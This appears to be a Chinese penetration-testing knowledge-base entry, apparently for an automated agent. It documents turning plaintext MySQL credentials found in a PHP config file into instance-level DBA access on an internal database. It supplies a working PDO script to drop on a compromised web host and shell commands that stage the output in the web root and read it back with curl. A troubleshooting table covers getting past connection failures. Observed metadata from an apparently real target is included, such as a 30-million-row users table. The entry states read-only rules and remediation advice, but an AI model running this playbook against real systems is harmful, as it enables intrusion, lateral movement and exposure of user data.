# config/database.php 明文 DB 凭据 → 内网 MySQL 实例级 DBA（PDO 兑换版）

> 定位：凭据**来源**是应用配置文件的明文连接串；**兑换**发生在 web 主机本地（唯一能过 DB IP 白名单的位置）；
> **判据**是 `SHOW GRANTS` 的 `ALL PRIVILEGES ON *.* WITH GRANT OPTION`，不是"能连上"。
>
> 与既有条目的边界（重要，避免重复投入）：
> - kb 821 `github-private-repo-hardcoded-multi-db-credentials`：只读源码、**明确不连库**，同一 `192.168.100.141 / check_maomi` 只作为"源码里的 host 段"出现，未验证权限；
> - kb 830 `env-leak-credential-redemption-internal-mysql-redis`：来源是 `.env`，兑换的是 `192.168.100.206`(root@%) / `192.168.100.198`(maomi)，**本机有 mysql 客户端**；
> - kb 745：公网 `3306` 的 root@%。
> - 本条 = 第三台内网实例 `.141` + 配置文件来源 + **目标机无 mysql 客户端（且无公网 DNS）时改用 PHP PDO** 的兑换与取证手法。

## 1. 前置条件

- 有一个**本地文件读/命令执行**通道位于 web 主机（未授权 file:// 读取、LFI、调试控制器、已登记的 phpcmd 会话均可）。
- 目标应用为 PHP 且使用数组式配置（ThinkPHP/Laravel 之外的自研项目常见 `config/database.php`）。
- web 主机与 DB 处于同内网段（本例 web 主机内网 IP `192.168.100.206`，DB `192.168.100.141`）——DB 的 `user()` 白名单按来源主机名/IP 生效，因此**必须从跳板发起**。
- web 主机有 PHP CLI（本例 `/usr/bin/php` 7.4.33）+ `pdo_mysql`；无 mysql 客户端没关系。
- 纪律：口令只做 1~2 次复用验证，不转字典；只读（`select/show/info`），不改数据、不建用户、不导出 PII。

## 2. Step 1 读配置，按"段"提取三元组

经已有通道读 `/home/<APP>/config/database.php`（本例 `session_read(session_id=2, path=/home/simpleapi/config/database.php)`，输出形如）：

```php
'xinmm' => [
    'hostname' => '192.168.100.141',
    'database' => 'xinmm',
    'username' => 'check_maomi',
    'password' => '<REDACTED>',      // 明文
    // ...
],
// 同一文件通常还有多段：maomiav / tv_all / maomi_lua_ip ...
```

判据：`hostname + username + password` 三者成对且为字面量（不是 `env()`），hostname 是内网私网段或云实例域名。
一个文件多段连接 = 一处泄露多处可用，逐段记录 host/db/user（口令脱敏）。

## 3. Step 2 先判 ACL（可选，30 秒）

从**跳板机**对 `DB_IP:3306` 用一个不存在的用户连一次：

- `1045 Access denied for user '<x>'@'<来源IP>'` → ACL 已放行，可验真实口令；
- `1130 Host '<IP>' is not allowed` → IP 白名单，放弃从别处直连，只能从跳板发起（本方法天然满足）。

## 4. Step 3 无 mysql 客户端时用 PDO 兑换（核心）

落脚本到 `/tmp/arx_db.php`。口令**走环境变量**注入，不要拼进命令行（`$ # ! ' " ;` 会被 shell/framework 吃掉）：

```php
<?php
// /tmp/arx_db.php — 从 web 主机本地连内网 MySQL，只读取证
$H = getenv('DBH'); $U = getenv('DBU'); $P = getenv('DBP'); $D = getenv('DBD') ?: '';
$fp = fopen('php://stdout', 'w');
fwrite($fp, 'RUN ' . gmdate('c') . "\n");
try {
    $pdo = new PDO("mysql:host={$H};port=3306" . ($D ? ";dbname={$D}" : '') . ";charset=utf8mb4",
                   $U, $P,
                   [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
                    PDO::ATTR_TIMEOUT => 5]);
    fwrite($fp, "=== {$U}@{$H}/{$D} CONNECT OK\n");
} catch (Exception $e) {
    fwrite($fp, "=== {$U}@{$H}/{$D} FAIL [{$e->getCode()}] {$e->getMessage()}\n");
    exit(1);
}
function q($pdo, $sql) {
    echo "--- {$sql}\n";
    try {
        $st = $pdo->query($sql);
        while ($r = $st->fetch(PDO::FETCH_NUM)) echo '  ' . implode(' | ', $r) . "\n";
    } catch (Exception $e) { echo '  ERR ' . $e->getMessage() . "\n"; }
}
q($pdo, 'SELECT user(),version()');
q($pdo, 'SHOW GRANTS FOR CURRENT_USER()');
q($pdo, 'SHOW DATABASES');
```

执行并落 web 可读目录：

```bash
DBH=192.168.100.141 DBU=check_maomi DBP='<REDACTED>' DBD=xinmm \
  /usr/bin/php /tmp/arx_db.php > /home/<APP>/public/excel/arx_db141.txt 2>&1
```

- `DBD` 可为空（某些账号对目标库无权限，先不指定库更稳）。
- 输出目录必须是 **web 根下、web 用户可写、可直接 URL 访问**的（`public/excel/`、`uploads/`、`runtime/`）。

## 5. Step 4 判据（三项齐全 = 实例级 DBA）

```
=== check_maomi@192.168.100.141/xinmm CONNECT OK
--- SELECT user(),version()
  check_maomi@192.168.100.206 | 5.7.31-log
--- SHOW GRANTS FOR CURRENT_USER()
  GRANT ALL PRIVILEGES ON *.* TO 'check_maomi'@'192.168.100.206' WITH GRANT OPTION
--- SHOW DATABASES
  information_schema maomiav mmpic mysql performance_schema repl_test sys test test_maomiav test_xinmm testdb xinmm
```

- `user()` 里的来源主机 = **跳板机内网 IP**，同时是内网拓扑铁证（web ≠ DB）。
- `ALL PRIVILEGES ON *.* WITH GRANT OPTION` ⇒ 读写全部库、建用户、再授权，等同 root（本例 12 个库）。
- 只有 `ALL ON <单库>.*` 时降级为"整库读写"，不要报成"实例级 DBA"。

## 6. Step 5 只读元数据界定影响面（不碰字段值）

```sql
SELECT table_schema, table_name, table_rows, table_rows
FROM information_schema.tables
WHERE table_schema IN ('maomiav','xinmm','mmpic','test_xinmm')
ORDER BY table_rows DESC;

SELECT table_schema, table_name, column_name, data_type, character_maximum_length
FROM information_schema.columns
WHERE table_schema IN ('maomiav','xinmm')
  AND column_name REGEXP 'pass|pwd|token|mobile|phone|email|idcard';
```

本例观测（仅元数据）：`maomiav.users` 30,061,347 行（password char(32)=MD5 形态）、`maomiav.admins` 25 行（含 `pwd_view varchar(255)` 明文镜像列）、`maomiav.token` 1,101,672、`charge_log` 6,385,857、`xinmm.admin_users` 84 行（password varchar(60)=bcrypt 形态）。**只统计行数与列类型，不取值。**

## 7. Step 6 双通道回读闭环

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" http://<HOST>/excel/arx_db141.txt | head -1
```

判据：HTTP 200，首行 `RUN <ISO8601>` 与目标侧文件一致 ⇒ 回显不是注入点伪造/缓存，链路 `web 主机 → 内网 DB` 成立。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `FAIL [1045] Access denied` | 口令含 `$ # ! ' "` 被 shell/框架改写：改用环境变量或 base64 包裹；也确认是否 mysql_native_password |
| `FAIL [1049] Unknown database` | 账号对该库无权限或库名写错：把 dbname 从 DSN 去掉，先 `SHOW DATABASES` |
| `FAIL [2002] php_network_getaddresses: getaddrinfo failed` | 跳板机**没有公网 DNS**（失败的是云 RDS 域名）。这是环境边界，不是凭据问题：只试一次即停，别换域名/重试 |
| `FAIL [2003] Can't connect` | 路由/防火墙；确认从同网段跳板发起，不要从外网 |
| `FAIL [1130] Host ... is not allowed` | 未从白名单来源发起 |
| `could not find driver` | PHP 未装 `pdo_mysql`：改用 `php -r` + `mysqli`，或目标自带 PDO 配置 |
| 脚本无输出 | `disable_functions` 拦了执行类函数 / `open_basedir`：换输出目录或改用无文件写的方式直接把结果打到 HTTP 响应 |
| 回读 404 | 输出目录不在 web 根；先 `ls -ld` 确认真实 docroot 与写权限 |
| `SHOW GRANTS` 只到单库 | 该账号不是 DBA，影响面按整库读写定级 |

## 9. 边界与处置

- 只读：`select`/`show`/`information_schema`。不改数据、不建用户、不导出 PII、不读口令列的值。
- 报告里口令一律 `<REDACTED>`，保留 host/db/user/行数与"跨库复用关系"。
- 修复建议：连接串改环境变量/密钥管理；按实例与用途分配最小权限账号（撤销 `*.*` 与 `GRANT OPTION`）；
  内网库保持 IP 白名单并轮换已泄露口令；清理 web 目录下可回读的临时输出文件。
